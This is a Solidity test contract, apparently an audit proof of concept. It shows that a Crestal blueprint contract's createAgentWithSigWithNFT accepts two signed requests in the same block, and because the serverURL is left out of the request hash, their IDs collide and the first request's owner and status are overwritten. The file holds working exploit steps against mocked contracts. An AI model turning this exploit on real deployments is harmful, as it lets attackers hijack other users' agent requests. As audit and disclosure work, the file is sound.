// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L12_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBADD);
    uint256 internal constant MAX_TOKEN_ID = type(uint256).max;
    uint256 internal constant SIGNER_PK = 0xA11CE;

    string internal PROPOSAL = "cHJvcG9zYWwtYmFzZTY0LWRhdGE=";
    string internal URL1 = "https://app.crestal.network/worker1";
    string internal URL2 = "https://app.crestal.network/worker2";

    function setupNft(address signer) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        // max-range tokenIds owned by the signer
        nft.mint(signer, MAX_TOKEN_ID);
        nft.mint(signer, MAX_TOKEN_ID - 1);
    }

    function signFor(string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(SIGNER_PK);
        setupNft(signer);

        bytes memory sig1 = signFor(URL1);
        bytes memory sig2 = signFor(URL2);

        _victim(signer);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Relayer submits both signed requests inside the same block (same block.timestamp)
        vm.startPrank(ATTACKER);
        bytes32 rid1 = blueprint.createAgentWithSigWithNFT(
            projectId, PROPOSAL, dummyAddress, URL1, sig1, MAX_TOKEN_ID
        );
        bool ok;
        bytes32 rid2;
        try blueprint.createAgentWithSigWithNFT(
            projectId, PROPOSAL, dummyAddress, URL2, sig2, MAX_TOKEN_ID - 1
        ) returns (bytes32 r) {
            ok = true;
            rid2 = r;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        // Harmful outcome: the duplicate signed request in the same block is accepted and
        // produces a colliding requestID (serverURL omitted from the hash), overwriting the
        // first request's deployment status/owner.
        assertTrue(ok, "duplicate signed agent request was rejected");
        assertTrue(rid1 == rid2, "requestIDs did not collide in same block");
    }
}
